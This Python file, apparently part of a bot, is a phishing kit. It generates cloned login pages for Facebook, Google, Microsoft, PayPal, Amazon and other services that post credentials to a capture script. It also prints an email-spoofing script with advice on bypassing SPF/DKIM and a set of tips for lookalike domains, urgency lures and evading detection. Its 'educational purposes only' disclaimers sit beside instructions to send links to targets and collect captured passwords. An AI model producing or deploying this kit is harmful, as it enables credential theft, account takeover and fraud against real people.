import aiohttp
import re
import random
import base64
from typing import Dict, List
import hashlib
import time

class PhishingTools:
    def __init__(self):
        self.session = None
        
    async def get_session(self):
        if self.session is None:
            self.session = aiohttp.ClientSession()
        return self.session
        
    async def close(self):
        if self.session:
            await self.session.close()
            
    async def generate_phishing_page(self, target_type: str) -> str:
        templates = {
            "facebook": self._facebook_template(),
            "instagram": self._instagram_template(),
            "google": self._google_template(),
            "microsoft": self._microsoft_template(),
            "paypal": self._paypal_template(),
            "amazon": self._amazon_template(),
            "linkedin": self._linkedin_template(),
            "twitter": self._twitter_template()
        }
        
        if target_type.lower() not in templates:
            return f"❌ Invalid type. Available: {', '.join(templates.keys())}"
            
        template = templates[target_type.lower()]
        
        return f"""
✅ **Phishing Page Generated**

Target: {target_type.upper()}
Generated at: {time.strftime('%Y-%m-%d %H:%M:%S')}

**HTML Code:**
```html
{template}
```

**Setup Instructions:**
1. Save as `index.html`
2. Host on free hosting (000webhost, InfinityFree, etc.)
3. Send link to target
4. Check `logs.txt` for captured credentials

⚠️ **Legal Warning:** For educational purposes only!
"""

    def _facebook_template(self) -> str:
        return '''<!DOCTYPE html>
<html>
<head>
    <title>Facebook - Log In or Sign Up</title>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <style>
        body { font-family: Helvetica, Arial, sans-serif; background: #f0f2f5; margin: 0; padding: 0; }
        .container { max-width: 400px; margin: 100px auto; padding: 20px; }
        .login-box { background: white; border-radius: 8px; padding: 20px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); }
        h1 { color: #1877f2; font-size: 48px; font-weight: bold; text-align: center; margin: 0 0 10px; }
        p { text-align: center; color: #606770; font-size: 18px; margin: 0 0 20px; }
        input { width: 100%; padding: 14px; margin: 6px 0; border: 1px solid #dddfe2; border-radius: 6px; font-size: 17px; box-sizing: border-box; }
        button { width: 100%; background: #1877f2; color: white; border: none; border-radius: 6px; font-size: 20px; font-weight: bold; padding: 14px; cursor: pointer; margin-top: 10px; }
        button:hover { background: #166fe5; }
    </style>
</head>
<body>
    <div class="container">
        <h1>facebook</h1>
        <p>Connect with friends and the world around you.</p>
        <div class="login-box">
            <form action="capture.php" method="POST">
                <input type="text" name="email" placeholder="Email or phone number" required>
                <input type="password" name="password" placeholder="Password" required>
                <button type="submit">Log In</button>
            </form>
        </div>
    </div>
</body>
</html>'''

    def _instagram_template(self) -> str:
        return '''<!DOCTYPE html>
<html>
<head>
    <title>Instagram</title>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <style>
        body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; background: #fafafa; margin: 0; padding: 0; }
        .container { max-width: 350px; margin: 80px auto; }
        .login-box { background: white; border: 1px solid #dbdbdb; border-radius: 1px; padding: 40px; text-align: center; }
        h1 { font-family: "Billabong", cursive; font-size: 48px; margin: 0 0 30px; }
        input { width: 100%; padding: 9px 8px; margin: 6px 0; border: 1px solid #dbdbdb; border-radius: 3px; font-size: 14px; background: #fafafa; box-sizing: border-box; }
        button { width: 100%; background: #0095f6; color: white; border: none; border-radius: 8px; font-size: 14px; font-weight: 600; padding: 8px; cursor: pointer; margin-top: 10px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="login-box">
            <h1>Instagram</h1>
            <form action="capture.php" method="POST">
                <input type="text" name="username" placeholder="Phone number, username, or email" required>
                <input type="password" name="password" placeholder="Password" required>
                <button type="submit">Log in</button>
            </form>
        </div>
    </div>
</body>
</html>'''

    def _google_template(self) -> str:
        return '''<!DOCTYPE html>
<html>
<head>
    <title>Sign in - Google Accounts</title>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <style>
        body { font-family: "Google Sans", Roboto, Arial, sans-serif; background: white; margin: 0; padding: 0; }
        .container { max-width: 450px; margin: 80px auto; padding: 40px; border: 1px solid #dadce0; border-radius: 8px; }
        .logo { text-align: center; margin-bottom: 20px; }
        h1 { font-size: 24px; font-weight: 400; color: #202124; text-align: center; margin: 0 0 30px; }
        input { width: 100%; padding: 13px 15px; margin: 8px 0; border: 1px solid #dadce0; border-radius: 4px; font-size: 16px; box-sizing: border-box; }
        input:focus { border-color: #1a73e8; outline: none; }
        button { background: #1a73e8; color: white; border: none; border-radius: 4px; font-size: 14px; font-weight: 500; padding: 10px 24px; cursor: pointer; margin-top: 20px; float: right; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <svg viewBox="0 0 75 24" width="75" height="24"><g><path fill="#4285F4" d="M67.954 16.303c-1.33 0-2.278-.608-2.886-1.804l7.967-3.3-.27-.68c-.495-1.33-2.008-3.79-5.102-3.79-3.068 0-5.622 2.41-5.622 5.96 0 3.34 2.53 5.96 5.92 5.96 2.73 0 4.31-1.67 4.97-2.64l-2.03-1.35c-.673.98-1.6 1.64-2.93 1.64zm-.203-7.27c1.04 0 1.92.52 2.21 1.264l-5.32 2.21c-.06-2.3 1.79-3.474 3.11-3.474z"></path></g></svg>
        </div>
        <h1>Sign in</h1>
        <form action="capture.php" method="POST">
            <input type="email" name="email" placeholder="Email or phone" required>
            <input type="password" name="password" placeholder="Enter your password" required>
            <button type="submit">Next</button>
        </form>
    </div>
</body>
</html>'''

    def _microsoft_template(self) -> str:
        return '''<!DOCTYPE html>
<html>
<head>
    <title>Sign in to your Microsoft account</title>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <style>
        body { font-family: "Segoe UI", "Segoe UI Web", Arial, Verdana, sans-serif; background: white; margin: 0; padding: 0; }
        .container { max-width: 440px; margin: 80px auto; padding: 44px; }
        .logo { width: 108px; height: 24px; margin-bottom: 20px; }
        h1 { font-size: 24px; font-weight: 600; color: #1b1b1b; margin: 0 0 16px; }
        input { width: 100%; padding: 10px 12px; margin: 8px 0; border: 1px solid #8c8c8c; font-size: 15px; box-sizing: border-box; }
        button { background: #0067b8; color: white; border: none; font-size: 15px; padding: 10px 12px; cursor: pointer; margin-top: 20px; min-width: 108px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">Microsoft</div>
        <h1>Sign in</h1>
        <form action="capture.php" method="POST">
            <input type="email" name="email" placeholder="Email, phone, or Skype" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit">Sign in</button>
        </form>
    </div>
</body>
</html>'''

    def _paypal_template(self) -> str:
        return '''<!DOCTYPE html>
<html>
<head>
    <title>Log in to your PayPal account</title>
    <meta charset="utf-8">
    <style>
        body { font-family: "PayPal-Sans", Helvetica, Arial, sans-serif; background: #f5f7fa; margin: 0; padding: 0; }
        .container { max-width: 400px; margin: 60px auto; background: white; border-radius: 8px; padding: 40px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
        h1 { color: #0070ba; font-size: 32px; margin: 0 0 30px; text-align: center; }
        input { width: 100%; padding: 12px; margin: 10px 0; border: 1px solid #cbd2d6; border-radius: 4px; font-size: 16px; box-sizing: border-box; }
        button { width: 100%; background: #0070ba; color: white; border: none; border-radius: 20px; font-size: 16px; padding: 14px; cursor: pointer; margin-top: 10px; }
    </style>
</head>
<body>
    <div class="container">
        <h1>PayPal</h1>
        <form action="capture.php" method="POST">
            <input type="email" name="email" placeholder="Email or mobile number" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit">Log In</button>
        </form>
    </div>
</body>
</html>'''

    def _amazon_template(self) -> str:
        return '''<!DOCTYPE html>
<html>
<head>
    <title>Amazon Sign-In</title>
    <meta charset="utf-8">
    <style>
        body { font-family: Arial, sans-serif; background: white; margin: 0; padding: 0; }
        .container { max-width: 350px; margin: 60px auto; border: 1px solid #ddd; border-radius: 4px; padding: 20px; }
        h1 { font-size: 28px; font-weight: 400; margin: 0 0 20px; }
        .logo { width: 100px; margin-bottom: 20px; }
        label { font-size: 13px; font-weight: 700; display: block; margin-bottom: 2px; }
        input { width: 100%; padding: 8px; margin-bottom: 14px; border: 1px solid #a6a6a6; border-radius: 3px; font-size: 13px; box-sizing: border-box; }
        button { width: 100%; background: linear-gradient(to bottom,#f7dfa5,#f0c14b); border: 1px solid #a88734; border-radius: 3px; padding: 8px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <h1>Sign in</h1>
        <form action="capture.php" method="POST">
            <label>Email or mobile phone number</label>
            <input type="text" name="email" required>
            <label>Password</label>
            <input type="password" name="password" required>
            <button type="submit">Sign in</button>
        </form>
    </div>
</body>
</html>'''

    def _linkedin_template(self) -> str:
        return '''<!DOCTYPE html>
<html>
<head>
    <title>LinkedIn: Log In or Sign Up</title>
    <meta charset="utf-8">
    <style>
        body { font-family: -apple-system, system-ui, BlinkMacSystemFont, "Segoe UI", Roboto, "Helvetica Neue", Arial, sans-serif; background: white; margin: 0; padding: 0; }
        .container { max-width: 400px; margin: 80px auto; padding: 24px; }
        h1 { color: #0a66c2; font-size: 32px; font-weight: 600; margin: 0 0 8px; }
        p { color: rgba(0,0,0,0.6); font-size: 14px; margin: 0 0 24px; }
        input { width: 100%; padding: 12px; margin: 8px 0; border: 1px solid rgba(0,0,0,0.6); border-radius: 4px; font-size: 16px; box-sizing: border-box; }
        button { width: 100%; background: #0a66c2; color: white; border: none; border-radius: 24px; font-size: 16px; font-weight: 600; padding: 12px; cursor: pointer; margin-top: 16px; }
    </style>
</head>
<body>
    <div class="container">
        <h1>Sign in</h1>
        <p>Stay updated on your professional world</p>
        <form action="capture.php" method="POST">
            <input type="email" name="email" placeholder="Email or phone" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit">Sign in</button>
        </form>
    </div>
</body>
</html>'''

    def _twitter_template(self) -> str:
        return '''<!DOCTYPE html>
<html>
<head>
    <title>X (Twitter)</title>
    <meta charset="utf-8">
    <style>
        body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; background: black; color: white; margin: 0; padding: 0; }
        .container { max-width: 400px; margin: 60px auto; padding: 40px; }
        h1 { font-size: 31px; font-weight: 700; margin: 0 0 36px; }
        input { width: 100%; padding: 12px; margin: 12px 0; background: black; border: 1px solid #333; border-radius: 4px; font-size: 17px; color: white; box-sizing: border-box; }
        button { width: 100%; background: white; color: black; border: none; border-radius: 20px; font-size: 15px; font-weight: 700; padding: 12px; cursor: pointer; margin-top: 20px; }
    </style>
</head>
<body>
    <div class="container">
        <h1>Sign in to X</h1>
        <form action="capture.php" method="POST">
            <input type="text" name="username" placeholder="Phone, email, or username" required>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit">Sign in</button>
        </form>
    </div>
</body>
</html>'''

    async def generate_email_spoof(self, sender_name: str, sender_email: str, subject: str, body: str) -> str:
        template = f'''
✅ **Email Spoofing Template**

**Python Script (using smtplib):**
```python
import smtplib
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart

def send_spoofed_email(target_email):
    sender = "{sender_email}"
    sender_name = "{sender_name}"
    
    msg = MIMEMultipart('alternative')
    msg['Subject'] = "{subject}"
    msg['From'] = f"{sender_name} <{sender}>"
    msg['To'] = target_email
    
    html_body = """
{body}
    """
    
    msg.attach(MIMEText(html_body, 'html'))
    
    # Use anonymous SMTP relay
    smtp_servers = [
        "smtp.gmail.com",  # Needs app password
        "smtp.mail.yahoo.com",
        "smtp-mail.outlook.com"
    ]
    
    try:
        server = smtplib.SMTP('localhost', 25)  # Or use relay service
        server.send_message(msg)
        server.quit()
        print(f"Email sent to {{target_email}}")
    except Exception as e:
        print(f"Error: {{e}}")

# Usage:
send_spoofed_email("target@example.com")
```

**Setup:**
1. Install local SMTP relay (postfix/sendmail)
2. Configure SPF/DKIM bypass
3. Use disposable VPS/VPN
4. Test deliverability

⚠️ **Legal Warning:** For educational purposes only!
'''
        return template

    async def get_phishing_statistics(self) -> str:
        stats = f"""
📊 **Phishing Statistics & Tips**

**Success Rates:**
• Generic emails: 3-5%
• Targeted (spear phishing): 30-40%
• With urgency/authority: 45-55%
• Clone phishing: 60-70%

**Best Practices:**
1. Use HTTPS (Let's Encrypt)
2. Clone legitimate login pages
3. Add urgency (account locked, verify now)
4. Use similar domain (facebo0k.com, g00gle.com)
5. Shorten URLs (bit.ly, tinyurl.com)
6. Test spam filters first

**Detection Avoidance:**
• Rotate hosting providers
• Use CloudFlare proxy
• Implement CAPTCHA
• Add SSL certificate
• Mirror real site structure

**Top Targets:**
1. Facebook (highest success)
2. Google/Gmail
3. Microsoft/Office 365
4. PayPal
5. Banking sites

⚠️ **Remember:** This is for educational/authorized testing only!
"""
        return stats
